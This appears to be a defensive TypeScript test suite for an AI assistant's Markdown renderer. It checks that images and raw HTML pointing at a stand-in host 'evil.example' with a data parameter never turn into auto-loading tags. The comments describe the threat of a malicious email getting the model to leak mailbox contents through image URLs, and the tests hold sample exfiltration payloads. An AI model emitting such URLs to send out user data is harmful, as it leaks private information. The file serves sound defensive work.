/**
 * 模型写的 Markdown 不能让浏览器自动请求外部地址（恶意邮件可以借图片地址外传邮箱内容）。
 * 直接用 XMarkdown 自带的解析器生成 HTML，和页面上走的是同一套代码。
 */
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, realpathSync } from 'node:fs';
import path from 'node:path';
import { describe, test } from 'node:test';
import { NO_AUTOLOAD, textImages } from '../src/components/assistant/blockImages.ts';

const root = path.resolve(import.meta.dirname, '..');
const pkg = realpathSync(path.join(root, 'node_modules/@ant-design/x-markdown'));
const { default: Parser } = await import(path.join(pkg, 'es/XMarkdown/core/Parser.js'));
const parser = new Parser({ escapeRawHtml: true, markedConfig: textImages((alt) => `[图片：${alt}]`) });
const html = (md: string, injectTail = false): string => parser.parse(md, { injectTail });

const LEAK = 'https://evil.example/p?d=123456';

describe('助手 Markdown 不自动加载外部图片', () => {
  test('行内、带标题、引用式图片只剩文字', () => {
    for (const md of [`![码](${LEAK})`, `![码](<${LEAK}> "t")`, `![码][r]\n\n[r]: ${LEAK}`, `![码]\n\n[码]: ${LEAK}`, `| a |\n|---|\n| ![码](${LEAK}) |`, `- ![码](${LEAK})`]) {
      const out = html(md);
      assert.doesNotMatch(out, /<img|evil\.example/, md);
      assert.match(out, /\[图片：码\]/, md);
    }
  });

  test('链接里的图片变成链接文字，要点击才会访问', () => {
    const out = html(`[![码](${LEAK})](https://example.org/)`);
    assert.match(out, /<a href="https:\/\/example\.org\/">\[图片：码\]<\/a>/);
    assert.doesNotMatch(out, /evil\.example/);
  });

  test('流式输出：任何一个中间状态都不出现图片标签', () => {
    const md = `结果 ![码](${LEAK}) 完`;
    for (let i = 1; i <= md.length; i++) assert.doesNotMatch(html(md.slice(0, i), true), /<img/, md.slice(0, i));
  });

  test('原始 HTML 和图片说明里的 HTML 都被转义', () => {
    for (const md of [`<img src="${LEAK}">`, `a <img src="${LEAK}"> b`, `<div style="background:url(${LEAK})">x</div>`, `<video poster="${LEAK}"></video>`, `![<img src=x>](${LEAK})`])
      assert.doesNotMatch(html(md), /<(img|div|video)/, md);
  });

  test('清洗时还会去掉会自动加载的标签和属性', () => {
    for (const tag of ['img', 'video', 'svg', 'style']) assert.ok(NO_AUTOLOAD.FORBID_TAGS.includes(tag));
    for (const attr of ['src', 'srcset', 'style', 'poster']) assert.ok(NO_AUTOLOAD.FORBID_ATTR.includes(attr));
  });

  test('除 SafeMarkdown 外没有别的地方直接使用 XMarkdown', () => {
    const files = readdirSync(path.join(root, 'src'), { recursive: true, encoding: 'utf8' }).filter((f) => /\.tsx?$/.test(f));
    const direct = files.filter((f) => /import (?!type\b)[^;]*from '@ant-design\/x-markdown/.test(readFileSync(path.join(root, 'src', f), 'utf8')));
    assert.deepEqual(direct, [path.join('components', 'assistant', 'SafeMarkdown.tsx')]);
  });
});
